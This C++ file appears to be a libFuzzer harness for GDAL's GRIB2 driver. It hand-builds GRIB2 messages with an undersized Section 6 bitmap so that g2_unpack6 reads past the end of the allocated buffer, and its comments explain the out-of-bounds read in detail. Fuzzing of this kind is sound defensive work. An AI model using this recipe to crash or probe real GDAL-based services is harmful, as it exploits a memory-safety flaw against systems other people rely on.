#include <cstdint>
#include <cstddef>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <vector>

#include "gdal.h"
#include "cpl_conv.h"
#include "cpl_error.h"
#include "cpl_vsi.h"

// Helper: write a big-endian integer of nbytes into buf.
static void put_be(std::vector<uint8_t> &buf, size_t pos, uint64_t val, int nbytes) {
    for (int i = nbytes - 1; i >= 0; --i) {
        buf[pos + (nbytes - 1 - i)] = static_cast<uint8_t>((val >> (8 * i)) & 0xff);
    }
}

static void ensure_registered() {
    static bool done = false;
    if (!done) {
        GDALAllRegister();
        CPLSetConfigOption("GRIB_NORMALIZE_UNITS", "NO");
        done = true;
    }
}

extern "C" int LLVMFuzzerTestOneInput(const uint8_t *data, size_t size) {
    ensure_registered();

    // We build a GRIB2 message whose Section 6 is an explicit bitmap
    // (indicator 0) but whose declared number of grid points (ndpts, from
    // Section 3) is large relative to the bytes actually present in
    // Section 6. This drives g2_unpack6 to call gbits for ndpts bits,
    // reading past the end of the allocated message buffer -- the same
    // root cause as the simple-packing crash, on the bitmap path.
    //
    // Carve the controlling fields from the fuzz input and hand the whole
    // range to the fuzzer (no clamping to "safe" values).

    if (size < 8) return 0;

    // Carve ndpts (number of grid points, Section 3) from the first bytes.
    // Give the full 32-bit range so the fuzzer can explore huge counts.
    uint32_t ndpts = (static_cast<uint32_t>(data[0]) << 24) |
                     (static_cast<uint32_t>(data[1]) << 16) |
                     (static_cast<uint32_t>(data[2]) << 8) |
                     (static_cast<uint32_t>(data[3]));

    // Carve a Section 6 extra-length value (how many bitmap bytes we claim
    // vs. actually write). The fuzzer owns the mismatch.
    uint16_t sec6_extra = (static_cast<uint16_t>(data[4]) << 8) |
                          static_cast<uint16_t>(data[5]);

    // Remaining bytes become appended payload / section tail content,
    // so mutations of the PoC flow into the packed region.
    const uint8_t *payload = data + 6;
    size_t payload_len = size - 6;
    if (payload_len > 4096) payload_len = 4096; // keep per-input work small

    std::vector<uint8_t> msg;
    msg.reserve(256 + payload_len);

    // ---- Section 0: Indicator Section (16 bytes) ----
    // "GRIB" + reserved(2) + discipline(1) + edition(1=2) + total length(8)
    msg.insert(msg.end(), {'G', 'R', 'I', 'B'});
    msg.push_back(0x00); // reserved
    msg.push_back(0x00); // reserved
    msg.push_back(0x00); // discipline 0 (meteorological)
    msg.push_back(0x02); // edition 2
    for (int i = 0; i < 8; ++i) msg.push_back(0x00); // total length placeholder

    // ---- Section 1: Identification Section ----
    // length(4)=21, section number(1)=1, then 16 content bytes.
    {
        size_t start = msg.size();
        for (int i = 0; i < 4; ++i) msg.push_back(0x00);
        msg.push_back(0x01); // section number 1
        // 16 bytes of identification content (center, subcenter, tables,
        // significance, year(2), month, day, hour, minute, second,
        // production status, type of data)
        for (int i = 0; i < 16; ++i) msg.push_back(0x00);
        put_be(msg, start, msg.size() - start, 4);
    }

    // ---- Section 3: Grid Definition Section ----
    // Use GDT 3.0 (Lat/Lon). We embed ndpts so the decoder believes there
    // are ndpts grid points, which flows into g2_unpack6 as ngpts.
    {
        size_t start = msg.size();
        for (int i = 0; i < 4; ++i) msg.push_back(0x00); // length placeholder
        msg.push_back(0x03);                             // section number 3
        msg.push_back(0x00);                             // source of grid def
        // number of data points (4 bytes) = ndpts
        for (int i = 0; i < 4; ++i) msg.push_back(0x00);
        put_be(msg, msg.size() - 4, ndpts, 4);
        msg.push_back(0x00); // number of octets for optional list
        msg.push_back(0x00); // interpretation of optional list
        // grid definition template number (2 bytes) = 0 (Lat/Lon)
        msg.push_back(0x00);
        msg.push_back(0x00);
        // GDT 3.0 template body (shape of earth etc.). Provide a minimal
        // but plausible set of template bytes. We fill with zeros; the
        // Nx/Ny that GDAL reads later can come from here but we only need
        // the decode path to reach Section 6 with ngpts=ndpts.
        // Lat/Lon template 3.0 is 72 octets of content after the template
        // number. Provide them.
        for (int i = 0; i < 72; ++i) msg.push_back(0x00);
        put_be(msg, start, msg.size() - start, 4);
    }

    // ---- Section 4: Product Definition Section ----
    // length(4), section number(1)=4, NV(2), PDT number(2)=0, template body.
    {
        size_t start = msg.size();
        for (int i = 0; i < 4; ++i) msg.push_back(0x00);
        msg.push_back(0x04); // section number 4
        msg.push_back(0x00); // NV high
        msg.push_back(0x00); // NV low
        msg.push_back(0x00); // PDT number high
        msg.push_back(0x00); // PDT number low (template 4.0)
        // PDT 4.0 content (34 octets)
        for (int i = 0; i < 34; ++i) msg.push_back(0x00);
        put_be(msg, start, msg.size() - start, 4);
    }

    // ---- Section 5: Data Representation Section ----
    // length(4), section number(1)=5, number of data points(4)=ndpts,
    // DRT number(2)=0 (simple packing), template body.
    {
        size_t start = msg.size();
        for (int i = 0; i < 4; ++i) msg.push_back(0x00);
        msg.push_back(0x05); // section number 5
        // number of data points
        for (int i = 0; i < 4; ++i) msg.push_back(0x00);
        put_be(msg, msg.size() - 4, ndpts, 4);
        // DRT number = 0 (simple packing)
        msg.push_back(0x00);
        msg.push_back(0x00);
        // DRT 5.0 content: reference value(4 IEEE), binary scale(2),
        // decimal scale(2), nbits(1), type(1) = 11 octets.
        msg.push_back(0x00); msg.push_back(0x00);
        msg.push_back(0x00); msg.push_back(0x00); // reference value
        msg.push_back(0x00); msg.push_back(0x00); // binary scale
        msg.push_back(0x00); msg.push_back(0x00); // decimal scale
        msg.push_back(0x08);                      // nbits = 8
        msg.push_back(0x00);                      // original field type
        put_be(msg, start, msg.size() - start, 4);
    }

    // ---- Section 6: Bit-Map Section (THE TARGET) ----
    // length(4), section number(1)=6, bitmap indicator(1)=0 (explicit
    // bitmap present), then the bitmap bytes. We deliberately provide a
    // SHORT bitmap (far fewer than ceil(ndpts/8) bytes) so that
    // g2_unpack6 -> gbits reads ndpts bits past the end of the message
    // buffer allocated in ReadGrib2Record.
    {
        size_t start = msg.size();
        for (int i = 0; i < 4; ++i) msg.push_back(0x00); // length placeholder
        msg.push_back(0x06);                             // section number 6
        msg.push_back(0x00); // bitmap indicator 0 => explicit bitmap present

        // Append a controlled (usually too small) number of bitmap bytes.
        // sec6_extra lets the fuzzer vary how many actual bytes exist.
        size_t nbitmap = static_cast<size_t>(sec6_extra & 0x3f); // 0..63 bytes
        for (size_t i = 0; i < nbitmap; ++i) {
            msg.push_back(payload_len ? payload[i % payload_len] : 0x00);
        }
        put_be(msg, start, msg.size() - start, 4);
    }

    // ---- Section 7: Data Section ----
    // length(4), section number(1)=7, data bytes. Keep it short; the
    // overflow we are chasing is in Section 6 (bitmap) decode, which
    // happens before the data unpack in g2_getfld.
    {
        size_t start = msg.size();
        for (int i = 0; i < 4; ++i) msg.push_back(0x00);
        msg.push_back(0x07); // section number 7
        // A few data bytes drawn from the payload.
        size_t ndata = payload_len > 16 ? 16 : payload_len;
        for (size_t i = 0; i < ndata; ++i) msg.push_back(payload[i]);
        put_be(msg, start, msg.size() - start, 4);
    }

    // ---- Section 8: End Section "7777" ----
    msg.insert(msg.end(), {'7', '7', '7', '7'});

    // Fix up total message length in Section 0 (octets 8..15).
    put_be(msg, 8, msg.size(), 8);

    // Hand the in-memory GRIB2 message to GDAL through the public open API.
    const char *fname = "/vsimem/grib_h6_bitmap.grb2";
    VSILFILE *fp = VSIFileFromMemBuffer(
        fname, reinterpret_cast<GByte *>(msg.data()),
        static_cast<vsi_l_offset>(msg.size()), FALSE);
    if (fp) VSIFCloseL(fp);

    CPLPushErrorHandler(CPLQuietErrorHandler);

    const char *const allowed[] = {"GRIB", nullptr};
    GDALDatasetH hDS = GDALOpenEx(fname, GDAL_OF_RASTER | GDAL_OF_READONLY,
                                  allowed, nullptr, nullptr);
    if (hDS) {
        // Touch the bands to drive any lazy decode path that might route
        // through GRIBRasterBand::LoadData -> ReadGribData as well.
        int nBands = GDALGetRasterCount(hDS);
        for (int b = 1; b <= nBands && b <= 4; ++b) {
            GDALRasterBandH hBand = GDALGetRasterBand(hDS, b);
            if (!hBand) continue;
            int nx = GDALGetRasterBandXSize(hBand);
            int ny = GDALGetRasterBandYSize(hBand);
            if (nx > 0 && ny > 0 && (long long)nx * ny <= 4096) {
                std::vector<double> tmp(static_cast<size_t>(nx) * ny);
                GDALRasterIO(hBand, GF_Read, 0, 0, nx, ny, tmp.data(), nx, ny,
                             GDT_Float64, 0, 0);
            }
        }
        GDALClose(hDS);
    }

    CPLPopErrorHandler();
    VSIUnlink(fname);
    return 0;
}